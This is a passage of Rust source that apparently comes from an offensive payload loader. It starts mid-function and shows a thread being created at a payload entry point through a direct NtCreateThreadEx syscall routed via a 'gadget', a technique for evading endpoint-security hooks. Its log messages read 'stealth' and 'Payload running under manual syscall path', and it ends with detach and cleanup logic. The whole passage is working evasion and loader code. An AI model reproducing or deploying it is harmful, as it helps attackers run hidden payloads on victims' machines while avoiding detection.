            &mut h_thread,
            0x1FFFFF,
            std::ptr::null_mut(),
            -1isize as *mut c_void,
            entry as *mut c_void,
            std::ptr::null_mut(),
            0,
            0,
            0,
            0,
            std::ptr::null_mut(),
            gadget,
        );

        if status < 0 {
            return Err(format!("NtCreateThreadEx failed: {:#X}", status));
        }

        log_stealth(&format!("Thread created: {:?}", h_thread));
        log_ok("Payload running under manual syscall path");

        if detach {
            let _ = CloseHandle(HANDLE(h_thread as isize));
            return Ok(());
        }

        WaitForSingleObject(HANDLE(h_thread as isize), INFINITE);
        let _ = CloseHandle(HANDLE(h_thread as isize));

        if let Some(t) = exception_table {
            (t.delete)(t.table);
        }
    }

    Ok(())
}